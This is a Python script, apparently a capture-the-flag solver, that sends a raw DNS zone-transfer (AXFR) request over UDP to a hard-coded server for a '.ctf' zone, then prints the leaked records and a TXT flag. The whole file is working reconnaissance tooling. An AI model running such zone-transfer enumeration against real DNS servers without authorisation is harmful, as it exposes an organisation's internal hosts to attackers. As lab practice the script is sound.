#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Zone Transfer - DNS TXT
عميل DNS خام (raw sockets) لأن أداة dig غير متوفرة على ويندوز.
منفذ TCP/15353 مغلق فيتعذّر إجراء AXFR التقليدي، لكن الخادم يستجيب
لطلب AXFR عبر UDP ويسكب المنطقة كاملة في رسالة واحدة.
"""
import random
import socket
import struct
import sys

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

SERVER, PORT, ZONE = "18.185.109.103", 15353, "nimbus-corp.ctf"
TYPES = {1: "A", 2: "NS", 5: "CNAME", 6: "SOA", 12: "PTR", 15: "MX",
         16: "TXT", 28: "AAAA", 252: "AXFR", 255: "ANY"}


def enc_name(name):
    out = b""
    for lab in name.strip(".").split("."):
        out += bytes([len(lab)]) + lab.encode()
    return out + b"\x00"


def build(name, qtype):
    header = struct.pack(">HHHHHH", random.randint(0, 0xFFFF), 0x0100, 1, 0, 0, 0)
    return header + enc_name(name) + struct.pack(">HH", qtype, 1)


def read_name(buf, off):
    labels, jumped, start = [], False, off
    while True:
        length = buf[off]
        if length & 0xC0 == 0xC0:                      # compression pointer
            ptr = struct.unpack(">H", buf[off:off + 2])[0] & 0x3FFF
            if not jumped:
                start = off + 2
            off, jumped = ptr, True
            continue
        off += 1
        if length == 0:
            break
        labels.append(buf[off:off + length].decode("latin1"))
        off += length
    return ".".join(labels), (start if jumped else off)


def parse_rrs(buf, off, count, out):
    for _ in range(count):
        name, off = read_name(buf, off)
        rtype, _cls, _ttl, rdlen = struct.unpack(">HHIH", buf[off:off + 10])
        off += 10
        rdata = buf[off:off + rdlen]
        if rtype == 16:                                 # TXT
            i, parts = 0, []
            while i < len(rdata):
                ln = rdata[i]
                parts.append(rdata[i + 1:i + 1 + ln].decode("latin1"))
                i += 1 + ln
            val = '"' + "".join(parts) + '"'
        elif rtype == 1:
            val = ".".join(str(b) for b in rdata)
        elif rtype in (2, 5, 12):
            val, _ = read_name(buf, off)
        elif rtype == 15:
            pref = struct.unpack(">H", rdata[:2])[0]
            mx, _ = read_name(buf, off + 2)
            val = f"{pref} {mx}"
        else:
            val = TYPES.get(rtype, str(rtype))
        out.append((name, TYPES.get(rtype, str(rtype)), val))
        off += rdlen
    return off


def query(name, qtype, timeout=5):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(timeout)
    try:
        sock.sendto(build(name, qtype), (SERVER, PORT))
        data, _ = sock.recvfrom(65535)
    except socket.timeout:
        return []
    finally:
        sock.close()
    _tid, _flags, qd, an, ns, _ar = struct.unpack(">HHHHHH", data[:12])
    off = 12
    for _ in range(qd):
        _, off = read_name(data, off)
        off += 4
    rrs = []
    off = parse_rrs(data, off, an, rrs)
    parse_rrs(data, off, ns, rrs)
    return rrs


def main():
    print(f"[+] server {SERVER}:{PORT} (UDP), zone {ZONE}")

    print("[+] TCP/15353 is closed, so a classic AXFR is impossible.")
    print("[+] requesting AXFR (type 252) over UDP instead...")
    rrs = query(ZONE, 252)
    print(f"[+] {len(rrs)} records returned in a single UDP datagram:")
    flag = None
    for name, rtype, val in rrs:
        print(f"    {name:32s} {rtype:6s} {val}")
        if rtype == "TXT" and "MOI{" in val:
            flag = val.strip('"')
    if flag:
        print("[FLAG] " + flag)
        return 0
    print("[-] no flag found")
    return 1


if __name__ == "__main__":
    sys.exit(main())
